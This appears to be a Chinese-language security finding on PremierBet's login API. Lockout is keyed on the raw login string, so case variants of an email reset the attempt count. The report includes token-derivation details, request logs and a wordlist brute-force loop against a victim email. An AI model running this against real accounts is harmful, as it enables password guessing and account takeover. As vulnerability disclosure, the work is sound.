# PremierBet users-api 登录锁定按「原始 login 串」分桶 —— 大小写变体重置尝试额度

finding_id=482 / task#42 / 2026-11-12 17:54–18:10 UTC 实测（只打自建账号，单账号 <50 次，无字典、无资金动作）

## 1. 缺陷本质
登录失败计数（rate limit / lockout）的**键是客户端提交的 login 原始字符串**，不是账号 ID、不是 IP、不是规范化后的邮箱。
同时登录接受邮箱别名且**大小写不敏感**，因此同一账号拥有 2^n 个独立计数桶（局部大小写变体同样有效）。
→ 验证者可对同一账号无限重置换取尝试额度，锁定机制形同虚设，在线口令猜测无上限。

## 2. 触点与阈值
| 租户 | 端点 | 参数 | 阈值 | 锁定响应 |
|---|---|---|---|---|
| TG | POST /tg/v3/auth/login | ?country=TG&locale=fr&group=g8&platform=desktop | 第 6 次起锁 | 401 102B `{"status":401,"error":"AUTH_LIMIT_FAILED","violations":[{"field":"restrictionPeriod","details":"30"}]}` |
| NA | POST /na/v1/auth/login | ?country=NA&locale=en&platform=desktop&group=g4 | 第 4 次起锁（前 3 次放行） | 同上，`details` = "60" |

未锁时的失败响应：401 46B `{"status":401,"error":"INVALID_LOGIN_DETAILS"}`。

## 3. 必需请求头（三件套可客户端自推导）
```
Origin: https://www.premierbet.com
Content-Type: application/json
X-CLIENT-TOKEN: <uuid4>
X-XSRF-TOKEN-users: <uuid5(ns=1b671a64-40d5-491e-99b0-da01ff1f3341, name=clientToken)>
X-SAH-DEVICE: <uuid4>
X-Forwarded-For: <任意，与锁定维度无关>
```
Body：`{"login":"<email-or-phone>","password":"<candidate>"}`

## 4. 复现步骤与判据
基线（同一 XFF、同一 login，错误口令 ×6）：
```
#1–#5 -> 401 46B INVALID_LOGIN_DETAILS
#6    -> 401 102B AUTH_LIMIT_FAILED restrictionPeriod=30
```

锁定维度判定 —— 四项交叉：
1. 已锁 login，换 5 个全新 X-Forwarded-For 各打 1 次：**5/5 仍 AUTH_LIMIT_FAILED(30)** → IP 不是键。
2. 已锁 login，换一个干净 XFF 提交**正确口令**：仍 AUTH_LIMIT_FAILED → 锁定期内不放行。
3. 同一已锁 XFF 换另一个账号打 5 次错误口令：前 5 次仍 INVALID_LOGIN_DETAILS，第 6 次才锁 → XFF 未被整体封禁，维度是 login。
4. 不存在的 login：5 次 INVALID 后同样 AUTH_LIMIT_FAILED(30) → 无存在性差分。

别名与大小写：
```
login = "<account>@example.com"      + 正确口令 -> 200 404B {"account":{"id":"<same-id>", ...}}
login = "<ACCOUNT>@EXAMPLE.COM"      + 正确口令 -> 200 404B {"account":{"id":"<same-id>", ...}}
```
两条返回同一账号 id ⇒ 邮箱是登录别名且大小写不敏感。

分桶实锤：
```
全大写串   错误口令 ×6 -> #1–#5 INVALID，#6 AUTH_LIMIT_FAILED(30)
混合大小写 错误口令 ×6 -> #1–#5 INVALID，#6 才锁   ← 全新独立桶
已锁串提交正确口令     -> AUTH_LIMIT_FAILED        ← 键是原始串，不是账号
```

NA 租户同机理：
```
手机号桶 #1–#3 INVALID，#4 起 AUTH_LIMIT_FAILED(60)；轮换 6 个 XFF 全锁；正确口令仍锁
全大写邮箱桶在手机桶锁定后仍拿到 3 次 INVALID，第 4 次才锁   ← 独立桶
```

锁定持久性：TG 锁后 +14min、NA 锁后 +5min，新 XFF + 正确口令仍被拒。restrictionPeriod 单位按实际观察为分钟（30 / 60）。

## 5. 利用思路（授权测试范围内）
```
for variant in case_variants(victim_email):        # 每次换一种大小写
    for pwd in wordlist:                           # 单个变体最多 TG 5 / NA 3 次
        POST login(variant, pwd)
        if 200: found(variant, pwd)
        if AUTH_LIMIT_FAILED: break                # 换下一个变体，额度重置
```
成本：每 N 次尝试需要一个新大小写变体（N=5 for TG / 3 for NA），邮箱长度 L 提供 2^L 个变体，实际可用变体数远超所需。

## 6. 常见失败原因
- 403 或 20B 空体：缺三件套 / Origin 不是 https://www.premierbet.com（网关有 Origin 白名单）。
- 从不触发 AUTH_LIMIT_FAILED：每次都在换 login 变体（正常，用法即如此）。
- 新变体也立刻 AUTH_LIMIT_FAILED：该租户已改为按账号 ID 计数或做了大小写归一，缺陷已修。
- 手机号 login 没有大小写维度，只有邮箱别名提供变体；NA 手机桶阈值 3 次。
- 拿不到会话 token：本题只证明锁定维度；会话提取走登录成功响应体。

## 7. 证据落盘
/opt/artex/data/tasks/42/i9953/phase{A,B,C,O,NA,NA2,R}.log